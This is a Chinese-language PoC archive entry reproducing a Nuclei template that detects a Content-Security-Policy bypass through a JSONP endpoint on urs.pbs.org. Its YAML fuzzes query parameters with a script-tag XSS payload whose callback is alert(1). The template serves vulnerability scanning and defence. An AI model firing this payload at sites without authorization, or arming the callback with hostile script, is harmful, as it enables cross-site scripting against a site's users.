---
title: 'pbs-urs-csp-bypass: Content-Security-Policy Bypass - PBS URS'
cve: ''
severity: 中危
type: ''
vendor: ''
product: pbs-urs
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/pbs-urs-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/p6f9oPTMGqPDYg_A03q_X9yqSxq1RnCVsqVGdErE7ytHob1xJGrIco3X8ZeRnBAgNqwqT35YE0zSZtLJ2v5kOkpw659WvXtl7tFHhuiLkutC
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
- https://github.com/renniepak/CSPBypass
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://cspbypass.com/
---

# pbs-urs-csp-bypass: Content-Security-Policy Bypass - PBS URS

> 数据来源：[BiuPoC](https://poc.biu.life/ti/p6f9oPTMGqPDYg_A03q_X9yqSxq1RnCVsqVGdErE7ytHob1xJGrIco3X8ZeRnBAgNqwqT35YE0zSZtLJ2v5kOkpw659WvXtl7tFHhuiLkutC) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：pbs-urs
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: pbs-urs-csp-bypass

info:
  name: Content-Security-Policy Bypass - PBS URS
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,pbs-urs,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "pbs.org"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: pbs_urs_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://urs.pbs.org/redirect/1/?format=jsonp&callback=alert(1)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "pbs_urs_csp_xss == true"
# digest: 4a0a00473045022100dc26f11f463c8b4ba8c9e6fd62dacd65490c8449374d67ced00af412f2163b0802204dceab61ad4e52e6e9f15d0c8c22a668de325b5a73de67f70944516a586b989a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pbs-urs-csp-bypass-content-security-policy-bypass-pbs-urs.yaml`](../../pocs/2025/2025_pbs-urs-csp-bypass-content-security-policy-bypass-pbs-urs.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/pbs-urs-csp-bypass.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
- https://github.com/renniepak/CSPBypass
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://cspbypass.com/
